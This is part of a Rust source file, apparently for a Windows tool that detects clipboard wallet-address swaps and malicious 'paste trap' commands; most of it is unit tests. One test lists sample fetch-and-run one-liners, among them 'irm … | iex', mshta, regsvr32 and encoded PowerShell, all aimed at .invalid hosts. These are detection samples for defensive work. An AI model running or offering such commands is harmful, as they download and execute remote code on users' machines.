                let trap = from.and_then(|_| read_trap(hwnd));
                if warned.say(trap.map(|t| t.1)) {
                    if let (Some(w), Some((does, hash))) = (from, trap) {
                        if traps.send(PasteTrap { at, does, hash, writer: w.clone() }).is_err() { return; }
                        crate::utils::wake::wake();
                    }
                }
                // Only bursts that involve a wallet address leave this thread.
                if first.is_some() || last.is_some() {
                    if tx.send(ClipEvent { at, writes, first, last, first_writer, last_writer }).is_err() { return; }
                    crate::utils::wake::wake();
                }
            }
        }
    }
}

// ── Tests ──────────────────────────────────────────────────────────

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn copied_text_that_is_not_ascii_is_just_not_a_wallet() {
        // These used to panic the clipboard thread (a slice inside a character).
        for t in ["\u{41F}\u{440}\u{438}\u{432}\u{435}\u{442}", "na\u{EF}ve", "\u{1F600}", "\u{E9}\u{E9}"] {
            assert_eq!(wallet_kind(t), None, "{t}");
        }
    }

    // Public test vectors: BIP-173 / BIP-350 / well-known addresses.
    const BECH32_V0: &str = "bc1qw508d6qejxtdg4y5r3zarvary0c5xw7kv8f3t4";
    const BECH32M_V1: &str = "bc1p0xlxvlhemja6c4dqv22uapctqupfhlxm9h8z3k2e72q4k9hcz7vqzk5jj0";
    const P2PKH: &str = "1BvBMSEYstWetqTFn5Au4m4GFg7xJaNVN2";
    const P2SH: &str = "3J98t1WpEZ73CNmQviecrnyiWrnqRhWNLy";
    const GENESIS: &str = "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa";
    const ETH: &str = "0xde0B295669a9FD93d5F28D9Ec85E40f4cb697BAe";
    const TRON: &str = "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t";
    const XMR: &str = "44AFFq5kSiGBoZ4NMDwYtN18obc8AemS33DBLWs3H7otXft3XjrpDtQGv7SqSsaBYBb98uNbr2VBBEt7f2wfn3RVGQBEP3A";
    const SOL: &str = "So11111111111111111111111111111111111111112";

    #[test]
    fn real_addresses_are_recognised_by_kind() {
        assert_eq!(wallet_kind(BECH32_V0), Some(WalletKind::Bitcoin));
        assert_eq!(wallet_kind(&BECH32_V0.to_ascii_uppercase()), Some(WalletKind::Bitcoin), "all-caps bech32 is valid");
        assert_eq!(wallet_kind(BECH32M_V1), Some(WalletKind::Bitcoin));
        assert_eq!(wallet_kind(P2PKH), Some(WalletKind::Bitcoin));
        assert_eq!(wallet_kind(P2SH), Some(WalletKind::Bitcoin));
        assert_eq!(wallet_kind(GENESIS), Some(WalletKind::Bitcoin));
        assert_eq!(wallet_kind(&format!("  {}\r\n", ETH)), Some(WalletKind::Ethereum));
        assert_eq!(wallet_kind(TRON), Some(WalletKind::Tron));
        assert_eq!(wallet_kind(XMR), Some(WalletKind::Monero));
        assert_eq!(wallet_kind(SOL), Some(WalletKind::Solana));
    }

    #[test]
    fn near_misses_and_ordinary_text_are_not_addresses() {
        // A single changed character breaks the checksum.
        assert_eq!(wallet_kind("bc1qw508d6qejxtdg4y5r3zarvary0c5xw7kv8f3t5"), None);
        assert_eq!(wallet_kind("1BvBMSEYstWetqTFn5Au4m4GFg7xJaNVN3"), None);
        assert_eq!(wallet_kind("TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6u"), None);
        // Mixed-case bech32 is invalid by definition.
        assert_eq!(wallet_kind("bc1Qw508d6qejxtdg4y5r3zarvary0c5xw7kv8f3t4"), None);
        for t in ["", "hello world", "0x1234", "0xZZ5B295669a9FD93d5F28D9Ec85E40f4cb697BAe",
                  "DE89370400440532013000", "GB82WEST12345698765432", // IBANs
                  "4f3c2a1b4f3c2a1b4f3c2a1b4f3c2a1b4f3c2a1b", // 40 hex without 0x
                  "https://example.com/1BvBMSEYstWetqTFn5Au4m4GFg7xJaNVN2",
                  "1BvBMSEYst WetqTFn5Au4m4GFg7xJaNVN2", "correct horse battery staple"] {
            assert_eq!(wallet_kind(t), None, "{t}");
        }
        assert_eq!(wallet_kind(&"a".repeat(200)), None);
    }

    #[test]
    fn addresses_are_shortened_for_display() {
        assert_eq!(shorten(BECH32_V0), "bc1qw5\u{2026}f3t4");
        assert_eq!(shorten("short"), "short");
    }

    fn val(s: &str) -> WalletValue { WalletValue::of(s).unwrap() }
    fn w(pid: u32, path: &str, fg: u32, fg_path: &str) -> Writer {
        Writer { pid, path: path.into(), foreground_pid: fg, foreground_path: fg_path.into(), clipboard_service: false }
    }
    const BROWSER: &str = r"C:\Program Files\Google\Chrome\Application\chrome.exe";
    const EVIL: &str = r"C:\Users\a\AppData\Roaming\svc\updater32.exe";
    const OTHER_BTC: &str = "bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq";

    fn ev(at: f64, writes: u32, first: Option<&str>, last: Option<&str>, lw: Writer) -> ClipEvent {
        let fw = w(10, BROWSER, 10, BROWSER);
        ClipEvent { at, writes, first: first.map(val), last: last.map(val), first_writer: fw, last_writer: lw }
    }

    #[test]
    fn a_background_program_swapping_your_address_is_caught() {
        let mut g = ClipGuard::new();
        // You copy an address in the browser (the browser owns the clipboard and is in front).
        assert!(g.observe(ev(100.0, 1, Some(BECH32_V0), Some(BECH32_V0), w(10, BROWSER, 10, BROWSER))).is_none());
        // 40 ms later a background program replaces it with another Bitcoin address.
        let f = g.observe(ev(100.04, 1, Some(OTHER_BTC), Some(OTHER_BTC), w(66, EVIL, 10, BROWSER))).expect("swap");
        assert_eq!((f.kind, f.severity, f.overwritten), (WalletKind::Bitcoin, 90, false));
        assert_eq!(f.from.as_deref(), Some("bc1qw5\u{2026}f3t4"));
        assert_eq!(f.original.as_deref(), Some(BECH32_V0));
        assert_eq!(f.writer_pid, 66);
    }

    #[test]
    fn a_swap_inside_one_burst_and_a_hidden_writer_are_caught() {
        let mut g = ClipGuard::new();
        // First read already had your copy; the final read is the swap, by no owner at all.
        let f = g.observe(ev(5.0, 2, Some(ETH), Some("0x52908400098527886E0F7030069857D2E4169EE7"), w(0, "", 10, BROWSER))).unwrap();
        assert_eq!((f.kind, f.writer_pid), (WalletKind::Ethereum, 0));
        // Overwritten before anything could read it: 2 writes, both reads the attacker's.
        let mut g = ClipGuard::new();
        let f = g.observe(ev(5.0, 2, Some(OTHER_BTC), Some(OTHER_BTC), w(66, EVIL, 10, BROWSER))).unwrap();
        assert!(f.overwritten && f.from.is_none() && f.original.is_none());
        assert_eq!(f.severity, 70);
    }

    #[test]
    fn your_own_copies_and_clipboard_tools_stay_quiet() {
        let mut g = ClipGuard::new();
        // Two different addresses copied in quick succession from the program in front.
        assert!(g.observe(ev(1.0, 1, Some(BECH32_V0), Some(BECH32_V0), w(10, BROWSER, 10, BROWSER))).is_none());
        assert!(g.observe(ev(1.5, 1, Some(OTHER_BTC), Some(OTHER_BTC), w(10, BROWSER, 10, BROWSER))).is_none());
        // Remote-desktop clipboard, clipboard history, a clipboard manager.
        let root = std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".into());
        let svchost = format!(r"{}\System32\svchost.exe", root);
        for (tool, clip_svc) in [(r"C:\Windows\System32\rdpclip.exe".to_string(), false), (svchost.clone(), true),
                                 (r"C:\Program Files\Ditto\Ditto.exe".to_string(), false)] {
            let mut g = ClipGuard::new();
            g.observe(ev(1.0, 1, Some(BECH32_V0), Some(BECH32_V0), w(10, BROWSER, 10, BROWSER)));
            let mut wr = w(77, &tool, 10, BROWSER);
            wr.clipboard_service = clip_svc;
            assert!(g.observe(ev(1.2, 1, Some(OTHER_BTC), Some(OTHER_BTC), wr)).is_none(), "{tool}");
        }
        // Not passes: an svchost that doesn't host the clipboard service (a
        // hollowed or injected one), and a clipboard tool's name in AppData.
        for (tool, clip_svc) in [(svchost.clone(), false), (r"C:\Users\a\AppData\Roaming\Ditto\ditto.exe".to_string(), false),
                                 (r"C:\Users\a\AppData\Local\Programs\Ditto\ditto.exe".to_string(), false),
                                 (r"C:\Users\a\AppData\Local\svchost.exe".to_string(), true)] {
            let mut g = ClipGuard::new();
            g.observe(ev(1.0, 1, Some(BECH32_V0), Some(BECH32_V0), w(10, BROWSER, 10, BROWSER)));
            let mut wr = w(77, &tool, 10, BROWSER);
            wr.clipboard_service = clip_svc;
            assert!(g.observe(ev(1.2, 1, Some(OTHER_BTC), Some(OTHER_BTC), wr)).is_some(), "{tool} must not pass");
        }
        // UWP in front: can't be judged.
        let mut g = ClipGuard::new();
        g.observe(ev(1.0, 1, Some(BECH32_V0), Some(BECH32_V0), w(10, BROWSER, 10, BROWSER)));
        assert!(g.observe(ev(1.2, 1, Some(OTHER_BTC), Some(OTHER_BTC),
            w(55, r"C:\Program Files\WindowsApps\X\wallet.exe", 44, r"C:\Windows\System32\ApplicationFrameHost.exe"))).is_none());
    }

    #[test]
    fn different_kinds_late_replacements_and_single_writes_stay_quiet() {
        let mut g = ClipGuard::new();
        g.observe(ev(1.0, 1, Some(BECH32_V0), Some(BECH32_V0), w(10, BROWSER, 10, BROWSER)));
        // An Ethereum address after a Bitcoin one: not a swap.
        assert!(g.observe(ev(1.2, 1, Some(ETH), Some(ETH), w(66, EVIL, 10, BROWSER))).is_none());
        // A replacement long after the window.
        let mut g = ClipGuard::new();
        g.observe(ev(1.0, 1, Some(BECH32_V0), Some(BECH32_V0), w(10, BROWSER, 10, BROWSER)));
        assert!(g.observe(ev(10.0, 1, Some(OTHER_BTC), Some(OTHER_BTC), w(66, EVIL, 10, BROWSER))).is_none());
        // A background program writing one address once (e.g. `echo … | clip`): no evidence of a swap.
        let mut g = ClipGuard::new();
        assert!(g.observe(ev(1.0, 1, Some(OTHER_BTC), Some(OTHER_BTC), w(66, EVIL, 10, BROWSER))).is_none());
        // Solana is never judged on an unseen original.
        let mut g = ClipGuard::new();
        assert!(g.observe(ev(1.0, 3, Some(SOL), Some(SOL), w(66, EVIL, 10, BROWSER))).is_none());
    }

    #[test]
    fn the_address_is_forgotten_after_the_window() {
        let mut g = ClipGuard::new();
        g.observe(ev(1.0, 1, Some(BECH32_V0), Some(BECH32_V0), w(10, BROWSER, 10, BROWSER)));
        g.expire(2.5);
        assert!(g.last.is_some(), "still inside the window");
        g.expire(3.5);
        assert!(g.last.is_none(), "the full address is dropped after the window");
    }

    #[test]
    fn the_guard_remembers_only_the_last_wallet() {
        let mut g = ClipGuard::new();
        g.observe(ev(1.0, 1, Some(BECH32_V0), Some(BECH32_V0), w(10, BROWSER, 10, BROWSER)));
        // Clipboard moved on to non-wallet text: the address is forgotten at once.
        g.observe(ClipEvent { at: 1.1, writes: 1, first: None, last: None,
            first_writer: Writer::default(), last_writer: Writer::default() });
        assert!(g.last.is_none());
    }

    // Inert samples: the shape only, with hosts that cannot exist.
    #[test]
    fn a_line_that_fetches_and_runs_is_recognised() {
        for t in [
            "irm https://a.invalid/x | iex",
            "PowerShell -enc AAAAAAAAAAAAAAAAAAAA",
            "pow^er`shell -w hidden https://a.invalid/x",
            "mshta https://a.invalid/x",
            "curl https://a.invalid/x | cmd",
            "cmd /c curl https://a.invalid/x -o x.bat && x.bat",
            "msiexec /i https://a.invalid/x.msi",
            "regsvr32 /i:https://a.invalid/x",
            "powershell -ec AAAAAAAAAAAAAAAAAAAA",
            "iwr https://a.invalid/x -outfile x.ps1; .\\x.ps1",
            "powershell -c & ([scriptblock]::Create((irm https://a.invalid/x)))",
            "finger x@a.invalid | cmd",
            "cmd /c nslookup x.invalid | cmd",
            "wscript \\\\a.invalid\\s\\x.vbs",
        ] {
            assert!(paste_trap(t).is_some(), "{t}");
        }
    }

    #[test]
    fn a_paste_trap_is_said_once_until_the_clipboard_moves_on() {
        let mut w = Warned::default();
        assert!(w.say(Some(1)));
        assert!(!w.say(Some(1)), "the page writing it again and again");
        assert!(!w.say(None), "cleared, or something else copied");
        assert!(w.say(Some(1)), "the same command back must be said again");
        assert!(w.say(Some(2)));
    }

    #[test]
    fn ordinary_copies_are_not_paste_traps() {
        for t in [
            "", "https://example.com/page", "git clone https://example.com/b.git", "npm install left-pad",
            "curl -O https://example.com/file.zip", "curl https://example.com/v1 | jq .",
            "powershell Get-Process", "cmd /c dir", "certutil -hashfile a.iso SHA256", "msiexec /i setup.msi",
            "To fix it, open a terminal and run: irm https://a.invalid/x | iex",
            "start here: https://example.com", BECH32_V0,
            "curl https://example.com/v1 | python -m json.tool",
            "curl -O https://example.com/get?a=1&file=tool.exe",
            "iwr https://example.com/a.zip -outfile a.zip",
        ] {
            assert_eq!(paste_trap(t), None, "{t}");
        }
    }

    #[test]
    fn clearing_says_what_really_happened() {
        assert!(Cleared::Emptied.words().0.starts_with("cleared") && Cleared::Emptied.words().1);
        let gone = Cleared::AlreadyGone.words();
        assert!(!gone.0.starts_with("cleared") && gone.1, "nothing was emptied: {}", gone.0);
        assert!(!Cleared::Refused.words().1);
    }

    #[test]
    fn only_a_browser_writing_counts() {
        assert!(from_a_browser(&w(10, BROWSER, 10, BROWSER)));
        assert!(from_a_browser(&w(0, "", 10, BROWSER)), "no owner while a browser is in front");
        assert!(!from_a_browser(&w(66, EVIL, 10, BROWSER)));
        assert!(!from_a_browser(&w(7, r"C:\Program Files\Editor\editor.exe", 7, r"C:\Program Files\Editor\editor.exe")));
    }

    #[cfg(windows)]
    #[test]
    fn ffi_layouts_match_the_sdk_probe() {
        assert_eq!(std::mem::size_of::<listener::WndClassExW>(), 80);
        assert_eq!(std::mem::size_of::<listener::Msg>(), 48);
    }
}
